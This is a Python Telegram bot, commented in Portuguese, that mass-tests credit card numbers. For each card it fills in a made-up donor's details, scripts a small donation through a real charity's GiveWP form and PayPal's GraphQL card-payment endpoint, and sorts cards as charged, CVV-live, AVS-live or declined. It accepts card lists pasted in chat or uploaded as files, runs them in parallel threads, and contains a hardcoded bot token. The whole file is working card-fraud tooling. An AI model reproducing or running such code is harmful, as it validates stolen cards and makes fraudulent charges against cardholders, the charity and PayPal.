import requests
import re
import time
import telebot
import random 
import threading
import queue
import os
import tempfile
from datetime import datetime
from telebot import types
from concurrent.futures import ThreadPoolExecutor, as_completed

# ==============================================================================
# CONFIGURAÇÕES INICIAIS
# ==============================================================================

# ⚠️ IMPORTANTE: Coloque seu NOVO token abaixo (o antigo foi exposto e pode ser inseguro)
API_TOKEN = '8598447955:AAFsnWR-7l26hGQydmPlOdgF2AFUqPZ1T8A' 

bot = telebot.TeleBot(API_TOKEN)

# Configuração de threads
max_threads = 5

# ==============================================================================
# LISTAS DE DADOS
# ==============================================================================
nomes = ["Liam", "Noah", "Oliver", "Elijah", "James", "William", "Benjamin", "Lucas", "Henry", 
         "Alexander", "Michael", "Daniel", "Matthew", "Joseph", "David", "Samuel", "John", "Ethan",
         "Jacob", "Logan", "Jackson", "Sebastian", "Jack", "Aiden", "Owen", "Leo", "Wyatt", "Jayden",
         "Gabriel", "Carter", "Luke", "Grayson", "Isaac", "Lincoln", "Mason", "Theodore", "Ryan",
         "Nathan", "Andrew", "Joshua", "Thomas", "Charles", "Caleb", "Christian", "Hunter", "Jonathan",
         "Eli", "Aaron", "Connor", "Isaiah", "Jaxon", "Nicholas", "Adrian", "Cameron", "Jordan",
         "Brayden", "Dominic", "Austin", "Ian", "Adam", "Elias", "Jose", "Anthony", "Colton", "Chase",
         "Jason", "Zachary", "Xavier", "Christopher", "Jace", "Cooper", "Kevin", "Nolan", "Parker",
         "Miles", "Asher", "Ryder", "Roman", "Evan", "Greyson", "Josiah", "Axel", "Wesley", "Leonardo",
         "Santiago", "Kayden", "Brandon", "Everett", "Rowan", "Micah", "Vincent", "Tyler", "Maximus",
         "Amir", "Kingston", "Justin", "Silas", "Declan", "Luca", "Carlos", "Max", "Diego", "Damian",
         "Harrison", "Brantley", "Brody", "George", "Maverick", "Braxton", "Jonah", "Timothy", "Jude"]

apelidos = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez",
            "Wilson", "Martinez", "Anderson", "Taylor", "Thomas", "Hernandez", "Moore", "Martin", "Thompson",
            "White", "Lee", "Perez", "Harris", "Clark", "Lewis", "Robinson", "Walker", "Young", "Allen",
            "King", "Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green", "Adams", "Nelson",
            "Baker", "Hall", "Rivera", "Campbell", "Mitchell", "Carter", "Roberts", "Gomez", "Phillips",
            "Evans", "Turner", "Diaz", "Parker", "Cruz", "Edwards", "Collins", "Reyes", "Stewart", "Morris",
            "Morales", "Murphy", "Cook", "Rogers", "Gutierrez", "Ortiz", "Morgan", "Cooper", "Peterson",
            "Bailey", "Reed", "Kelly", "Howard", "Ramos", "Kim", "Cox", "Ward", "Richardson", "Watson",
            "Brooks", "Chavez", "Wood", "James", "Bennett", "Gray", "Mendoza", "Ruiz", "Hughes", "Price",
            "Alvarez", "Castillo", "Sanders", "Patel", "Myers", "Long", "Ross", "Foster", "Jimenez",
            "Powell", "Jenkins", "Perry", "Russell", "Sullivan", "Bell", "Coleman", "Butler", "Henderson",
            "Barnes", "Gonzales", "Fisher", "Vasquez", "Simmons", "Romero", "Jordan", "Patterson", "Alexander"]

# ==============================================================================
# FUNÇÕES UTILITÁRIAS
# ==============================================================================

def clean_text(text):
    """Remove todos caracteres que podem quebrar HTML ou causar erros"""
    if not text:
        return "Verificacao"
    
    replacements = {
        '<': '', '>': '', '&': 'e', '"': '', "'": '',
        '`': '', '~': '', '|': '', '\\': '', '/': ' ',
        '{': '', '}': '', '[': '', ']': '', '(': '', ')': '',
        '*': '', '+': '', '=': '', '^': '', '%': '',
        '$': '', '#': '', '@': '', '!': '', '?': '',
        ';': '', ':': ' ', ',': '', '.': ' ', 
        'ㅤ': ' ', '\u200b': ' ', '\u200c': ' ', '\u200d': ' ',
        '\u202e': ' ', '\u202d': ' ',
    }
    
    for char, replacement in replacements.items():
        text = text.replace(char, replacement)
    
    text = re.sub(r'[^\x00-\x7F]+', ' ', text)
    text = ' '.join(text.split())
    return text[:30].strip()

def reg(card_details):
    pattern = r'(\d{16}\|\d{1,2}\|\d{2,4}\|\d{3})'
    match = re.search(pattern, card_details)
    if match:
        return match.group(1)
    return 'None'

def get_bin_info(bin_number):
    try:
        data = requests.get(f'https://bins.antipublic.cc/bins/{bin_number}', timeout=3).json()
        return data
    except:
        return {}

def format_year(yy):
    yy = str(yy).strip()
    if len(yy) == 2:
        return f"20{yy}"
    elif len(yy) == 4:
        return yy
    else:
        return yy

def format_result_line(cc, result_raw, bin_info, elapsed, username="Mass Check", index=0):
    if "|" in result_raw:
        status_full, response_msg = result_raw.split("|", 1)
    else:
        status_full = result_raw
        response_msg = result_raw
    
    brand = bin_info.get('brand', 'Unknown')
    bank = bin_info.get('bank', 'Unknown')
    country = bin_info.get('country_name', 'Unknown')
    country_flag = bin_info.get('country_flag', '🇺🇸')
    
    if 'CHARGE 2$ ✅' in status_full:
        status_main = "Charged 🔥"
    elif 'Approve ❎' in status_full:
        status_main = "3DS Required"
    elif 'APPROVED CCN ✅' in status_full:
        status_main = "CCN Live"
    elif 'APPROVED - AVS ✅' in status_full:
        status_main = "AVS Live"
    elif 'APPROVED ✅' in status_full:
        status_main = "Approved"
    elif 'DECLINED ❌' in status_full:
        status_main = "Declined"
    else:
        status_main = "Unknown"
    
    status_line = f"𝘾 𝙃 𝙆 𝕏 [ 𝙒 𝙄 𝙕 ]:\n✗ 𝑺𝒕𝒂𝒕𝒖𝒔 ↬ {status_full} / {status_main}"
    
    return f"""#{index+1:03d} {status_line}

⊀ 𝐂𝐚𝐫𝐝
⤷ {cc}
⊀ 𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ➵ 𝙋𝙖𝙮𝙥𝙖𝙡 𝟭0$
⊀ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞 ➵ {response_msg}
𝐁𝐫𝐚𝐧𝐝 ➵ {brand}
𝐁𝐚𝐧𝐤 ➵ {bank}
𝐂𝐨𝐮𝐧𝐭𝐫𝐲 ➵ {country} {country_flag}
⌬ 𝐔𝐬𝐞𝐫 ➵ {username}
⌥ 𝐃𝐄𝐕 ➵ @Lorde_Pc
⌬ 𝐄𝐥𝐚𝐩𝐬𝐞𝐝 ➵ {elapsed:.2f}s

"""

# ==============================================================================
# LÓGICA DO CHECKER (GATEWAY)
# ==============================================================================

def brn6(ccx):
    ccx = ccx.strip()
    parts = ccx.split("|")
    
    if len(parts) != 4:
        return f"DECLINED ❌|Invalid card format"
    
    cc = parts[0]
    mm = parts[1]
    yy_raw = parts[2]
    cvv = parts[3]
    yy = format_year(yy_raw)
    
    r = requests.Session()
    # Timeout ajustado para evitar travamentos longos
    r.request = lambda method, url, **kwargs: requests.Session.request(r, method, url, timeout=10, **kwargs)
    
    codigos_postais_ny_manhattan = [
        '10001', '10002', '10003', '10004', '10005', '10006', '10007', '10009', '10010',
        '10011', '10012', '10013', '10014', '10016', '10017', '10018', '10019', '10021'
    ]
    
    try:
        nome = random.choice(nomes)
        apelido = random.choice(apelidos)
        postal = random.choice(codigos_postais_ny_manhattan)
        numero = f"201{random.randint(0, 9999999):07d}"
        email = f"{nome.lower()}{apelido.lower()}{random.randint(10,999)}@gmail.com"
        
        headers = {
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
        }
        
        # 1. Obter Hash
        r.get('https://www.brightercommunities.org/donate-form/', headers=headers)

        data = {'action': 'give_donation_form_reset_all_nonce', 'give_form_id': '1938'}
        relf = r.post('https://www.brightercommunities.org/wp-admin/admin-ajax.php', headers=headers, data=data).text
        
        try:
            hash_val = re.search('"give_form_hash":"(.*?)"', relf).group(1)
        except:
            return "DECLINED ❌|Security Hash Error"

        files = {
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, '1938-1'),
            'give-form-id': (None, '1938'),
            'give-form-title': (None, 'Donation Form'),
            'give-current-url': (None, 'https://www.brightercommunities.org/donate-form/'),
            'give-form-url': (None, 'https://www.brightercommunities.org/donate-form/'),
            'give-form-minimum': (None, '5.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, hash_val),
            'give-price-id': (None, 'custom'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '5.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, nome),
            'give_last': (None, apelido),
            'give_email': (None, email),
            'give_action': (None, 'purchase'),
            'give-gateway': (None, 'paypal-commerce'),
            'action': (None, 'give_process_donation'),
            'give_ajax': (None, 'true'),
        }

        r.post('https://www.brightercommunities.org/wp-admin/admin-ajax.php', headers=headers, files=files)
        time.sleep(0.2)
        
        # 2. Criar Order
        params = {'action': 'give_paypal_commerce_create_order'}
        # Reutilizando files ajustado para o segundo request se necessário, ou simplificando
        # O original reutilizava a variável 'files' mas com menos campos, vamos simplificar para manter a lógica original:
        files_order = files.copy()
        del files_order['give_action']
        del files_order['action']
        del files_order['give_ajax']

        response = r.post('https://www.brightercommunities.org/wp-admin/admin-ajax.php', params=params, headers=headers, files=files_order)

        try:
            id_value = response.json()['data']['id']
        except:
            return "DECLINED ❌|Failed to get Order ID"

        time.sleep(0.5)
        
        # 3. GraphQL Payment
        json_data = {
            'query': '\n        mutation payWithCard(\n            $token: String!\n            $card: CardInput\n            $paymentToken: String\n            $phoneNumber: String\n            $firstName: String\n            $lastName: String\n            $shippingAddress: AddressInput\n            $billingAddress: AddressInput\n            $email: String\n            $currencyConversionType: CheckoutCurrencyConversionType\n            $installmentTerm: Int\n            $identityDocument: IdentityDocumentInput\n            $feeReferenceId: String\n        ) {\n            approveGuestPaymentWithCreditCard(\n                token: $token\n                card: $card\n                paymentToken: $paymentToken\n                phoneNumber: $phoneNumber\n                firstName: $firstName\n                lastName: $lastName\n                email: $email\n                shippingAddress: $shippingAddress\n                billingAddress: $billingAddress\n                currencyConversionType: $currencyConversionType\n                installmentTerm: $installmentTerm\n                identityDocument: $identityDocument\n                feeReferenceId: $feeReferenceId\n            ) {\n                flags {\n                    is3DSecureRequired\n                }\n                cart {\n                    intent\n                    cartId\n                    buyer {\n                        userId\n                        auth {\n                            accessToken\n                        }\n                    }\n                    returnUrl {\n                        href\n                    }\n                }\n                paymentContingencies {\n                    threeDomainSecure {\n                        status\n                        method\n                        redirectUrl {\n                            href\n                        }\n                        parameter\n                    }\n                }\n            }\n        }\n        ',
            'variables': {
                'token': id_value,
                'card': {
                    'cardNumber': cc,
                    'type': 'MASTER_CARD',
                    'expirationDate': f'{mm}/{yy}',
                    'postalCode': postal,
                    'securityCode': cvv,
                },
                'phoneNumber': numero,
                'firstName': nome,
                'lastName': apelido,
                'billingAddress': {
                    'givenName': nome,
                    'familyName': apelido,
                    'state': 'NY',
                    'country': 'US',
                    'line1': '47W 13th street ',
                    'city': 'New York ',
                    'postalCode': postal,
                },
                'shippingAddress': {
                    'givenName': nome,
                    'familyName': apelido,
                    'state': 'NY',
                    'country': 'US',
                    'line1': '47W 13th street ',
                    'city': 'New York ',
                    'postalCode': postal,
                },
                'email': email,
                'currencyConversionType': 'PAYPAL',
            },
            'operationName': None,
        }

        response = r.post('https://www.paypal.com/graphql?fetch_credit_form_submit', headers=headers, json=json_data)
        last = response.text
        
        if ('ADD_SHIPPING_ERROR' in last or 'NEED_CREDIT_CARD' in last or '"status": "succeeded"' in last or 
            'Thank You For Donation.' in last or 'Your payment has already been processed' in last or 'Success ' in last):
            return 'CHARGE 2$ ✅|Charged successfully'
        elif 'is3DSecureRequired' in last or 'OTP' in last:
            return 'Approve ❎|3DS Required'
        elif 'INVALID_SECURITY_CODE' in last:
            return 'APPROVED CCN ✅|CCN Live'
        elif 'INVALID_BILLING_ADDRESS' in last:
            return 'APPROVED - AVS ✅|AVS Live'
        elif 'EXISTING_ACCOUNT_RESTRICTED' in last:
            return 'APPROVED ✅|Approved'
        else:
            try:
                response_json = response.json()
                if 'errors' in response_json and len(response_json['errors']) > 0:
                    message = response_json['errors'][0].get('message', 'Unknown error')
                    if 'data' in response_json['errors'][0] and len(response_json['errors'][0]['data']) > 0:
                        code = response_json['errors'][0]['data'][0].get('code', 'NO_CODE')
                        return f'DECLINED ❌|{code}'
                    return f'DECLINED ❌|{message}'
                return f'DECLINED ❌|Refused'
            except:
                return f'DECLINED ❌|Refused'
                
    except requests.exceptions.Timeout:
        return "DECLINED ❌|Request timeout"
    except Exception as e:
        return f"DECLINED ❌|Error: {str(e)[:50]}"

# ==============================================================================
# COMANDOS DO BOT
# ==============================================================================

@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    menu_text = f'''𝘾 𝙃 𝙆 𝕏 [ 𝙒 𝙄 𝙕 ] 
    
🤖 Comandos Disponíveis:

🔄 Verificação Simples
→ /pp [cartão] - Verificar um cartão
→ Responda um cartão com /pp

📁 Verificação em Massa  
→ /mpp [cartões] - Verificar múltiplos cartões
→ Responda lista de cartões com /mpp

📄 Verificação por Arquivo
→ Envie um arquivo .txt com cartões

⚡ Configuração de Threads
→ /thread [1-15] - Ajustar threads
→ Threads atuais: {max_threads}

📊 Status
→ /status - Verificar status do bot

🔧 Desenvolvedor
→ @Lorde_Pc'''
    bot.reply_to(message, menu_text)

@bot.message_handler(commands=['status'])
def check_status(message):
    status_text = f'''𝘾 𝙃 𝙆 𝕏 [ 𝙎 𝙏 𝘼 𝙏 𝙐 𝙎 ]

⚡ Status do Bot:
✅ Bot: Online & Rodando
🔁 Threads: {max_threads} (PARALELO!)
🔄 Gateway: PayPal 10$
📊 Versão: 4.1 (Anti-Crash)
👨‍💻 Desenvolvedor: @Lorde_Pc
⚡ Velocidade: ~3-5s/cartão'''
    bot.reply_to(message, status_text)

@bot.message_handler(commands=['thread'])
def set_threads(message):
    global max_threads
    try:
        args = message.text.split()
        if len(args) > 1:
            new_threads = int(args[1])
            if 1 <= new_threads <= 15:
                max_threads = new_threads
                bot.reply_to(message, f"✅ Threads atualizados para: {max_threads}")
            else:
                bot.reply_to(message, "❌ Por favor, insira um número entre 1 e 15")
        else:
            bot.reply_to(message, f"📊 Threads atuais: {max_threads}\nUse: /thread [1-15]")
    except ValueError:
        bot.reply_to(message, "❌ Formato de número inválido")

# ==============================================================================
# LÓGICA DE PROCESSAMENTO EM MASSA
# ==============================================================================

def process_cc_list(chat_id, cc_list, source_name="Verificação em Massa"):
    gate = '𝙋𝙖𝙮𝙥𝙖𝙡 𝟭0$'
    safe_source = clean_text(source_name)
    
    init_msg = bot.send_message(
        chat_id, 
        f"⚡ Iniciando verificação PARALELA...\n"
        f"📄 Fonte: {safe_source}\n"
        f"🗂️ Total: {len(cc_list)} cartões\n"
        f"🧵 Threads: {max_threads}\n"
        f"━━━━━━━━━━━━━━━━━━━━"
    )
    
    results_by_index = {}
    results_lock = threading.Lock()
    
    completed_count = 0
    approved_charged = []
    approved_ccn = []
    approved_avs = []
    approved_3ds = []
    approved_regular = []
    declined_list = []
    
    last_update_time = time.time()
    start_time = time.time()
    
    def process_card_with_index(card_index, cc):
        nonlocal completed_count
        card_start = time.time()
        result_raw = brn6(cc)
        elapsed = time.time() - card_start
        
        bin_info = get_bin_info(cc[:6])
        
        with results_lock:
            results_by_index[card_index] = {
                'cc': cc, 'result': result_raw, 'bin_info': bin_info, 'elapsed': elapsed
            }
            completed_count += 1
            
            if 'CHARGE 2$ ✅' in result_raw: approved_charged.append(cc)
            elif 'APPROVED CCN ✅' in result_raw: approved_ccn.append(cc)
            elif 'APPROVED - AVS ✅' in result_raw: approved_avs.append(cc)
            elif 'Approve ❎' in result_raw: approved_3ds.append(cc)
            elif 'APPROVED ✅' in result_raw: approved_regular.append(cc)
            elif 'DECLINED ❌' in result_raw: declined_list.append(cc)
    
    with ThreadPoolExecutor(max_workers=max_threads) as executor:
        for idx, cc in enumerate(cc_list):
            executor.submit(process_card_with_index, idx, cc)
        
        total_cards = len(cc_list)
        while completed_count < total_cards:
            time.sleep(0.5)
            current_time = time.time()
            if current_time - last_update_time > 2.0: # Atualiza a cada 2s
                with results_lock:
                    total_approved = (len(approved_charged) + len(approved_ccn) + 
                                    len(approved_avs) + len(approved_3ds) + len(approved_regular))
                    progress_percent = int((completed_count / total_cards) * 100)
                    progress_bar = "[" + "■" * (progress_percent // 10) + "□" * (10 - (progress_percent // 10)) + "]"
                    elapsed_total = current_time - start_time
                    
                    progress_msg = f"""⚡ Verificação PARALELA {progress_bar}

🗂️ Total: {total_cards} | ✅ Aprovados: {total_approved} | ❌ Recusados: {len(declined_list)}
📊 Progresso: {completed_count}/{total_cards} ({progress_percent}%)
🧵 Threads Ativas: {max_threads}
⏱️ Tempo: {elapsed_total:.1f}s
━━━━━━━━━━━━━━━━━━━━"""
                    try:
                        bot.edit_message_text(chat_id=chat_id, message_id=init_msg.message_id, text=progress_msg)
                    except: pass
                    last_update_time = current_time
    
    total_time = time.time() - start_time
    total_approved = len(approved_charged) + len(approved_ccn) + len(approved_avs) + len(approved_3ds) + len(approved_regular)
    
    # Criar arquivo TXT
    temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.txt', delete=False, encoding='utf-8')
    temp_file.write(f"RESULTADOS - {safe_source}\nTotal: {len(cc_list)} | Threads: {max_threads}\n\n")
    
    if total_approved > 0:
        temp_file.write(f"✅ APROVADOS ({total_approved})\n")
        for lst in [approved_charged, approved_ccn, approved_avs, approved_3ds, approved_regular]:
            for cc in lst: temp_file.write(f"{cc}\n")
        temp_file.write("\n")
        
    temp_file.write(f"❌ RECUSADOS ({len(declined_list)})\n")
    for cc in declined_list: temp_file.write(f"{cc}\n")
    
    temp_file.write("\n--- DETALHES COMPLETOS ---\n")
    for i in range(len(cc_list)):
        if i in results_by_index:
            data = results_by_index[i]
            temp_file.write(format_result_line(data['cc'], data['result'], data['bin_info'], data['elapsed'], safe_source, i))
    
    temp_file.close()
    
    summary_msg = f"""📊 CONCLUÍDO ✅
━━━━━━━━━━━━━━━━━━━━
🗂️ Total: {len(cc_list)}
⏱️ Tempo: {total_time:.1f}s
✅ Aprovados: {total_approved}
❌ Recusados: {len(declined_list)}
━━━━━━━━━━━━━━━━━━━━"""
    
    try:
        bot.edit_message_text(chat_id=chat_id, message_id=init_msg.message_id, text=summary_msg)
        with open(temp_file.name, 'rb') as file:
            bot.send_document(chat_id=chat_id, document=file, caption="📄 Resultados Finais")
    except Exception as e:
        bot.send_message(chat_id, f"Erro ao enviar arquivo: {e}")
    
    try: os.unlink(temp_file.name)
    except: pass

@bot.message_handler(func=lambda message: message.text.lower().startswith(('/pp', '.pp')))
def respond_to_pp(message):
    cc_raw = message.reply_to_message.text if message.reply_to_message else message.text
    cc = str(reg(cc_raw))
    
    if cc == 'None':
        bot.reply_to(message, "❌ Cartão inválido. Use /pp [cc]")
        return
        
    msg = bot.reply_to(message, "🔍 Verificando...")
    start_time = time.time()
    result = brn6(cc)
    
    bin_info = get_bin_info(cc[:6])
    elapsed = time.time() - start_time
    user_name = clean_text(message.from_user.first_name)
    
    final_msg = format_result_line(cc, result, bin_info, elapsed, user_name)
    bot.edit_message_text(chat_id=message.chat.id, message_id=msg.message_id, text=final_msg)

@bot.message_handler(commands=['mpp'])
def mass_check(message):
    cc_text = message.reply_to_message.text if message.reply_to_message else message.text.replace('/mpp', '', 1)
    cc_list = re.findall(r'\d{16}\|\d{1,2}\|\d{2,4}\|\d{3}', cc_text)
    
    if not cc_list:
        bot.reply_to(message, "❌ Nenhum cartão encontrado.")
        return
        
    process_cc_list(message.chat.id, cc_list, f"Comando MPP - {message.from_user.first_name}")

@bot.message_handler(content_types=['document'])
def handle_document(message):
    if not message.document.file_name.endswith('.txt'): return
    
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded = bot.download_file(file_info.file_path)
        cc_list = re.findall(r'\d{16}\|\d{1,2}\|\d{2,4}\|\d{3}', downloaded.decode('utf-8'))
        
        if cc_list:
            bot.reply_to(message, f"📄 Arquivo recebido. Processando {len(cc_list)} cartões...")
            process_cc_list(message.chat.id, cc_list, f"Arquivo {message.document.file_name}")
        else:
            bot.reply_to(message, "❌ Nenhum cartão válido no arquivo.")
    except Exception as e:
        bot.reply_to(message, f"❌ Erro ao ler arquivo: {e}")

# ==============================================================================
# INICIALIZAÇÃO ROBUSTA (ANTI-CRASH)
# ==============================================================================

if __name__ == "__main__":
    print("🤖 Bot Iniciado - Sistema Anti-Queda Ativo")
    print("✅ Pressione Ctrl+C para parar")
    
    while True:
        try:
            bot.polling(non_stop=True, interval=0, timeout=60)
        except Exception as e:
            print(f"⚠️ Conexão perdida: {e}")
            print("🔄 Reconectando em 5 segundos...")
            time.sleep(5)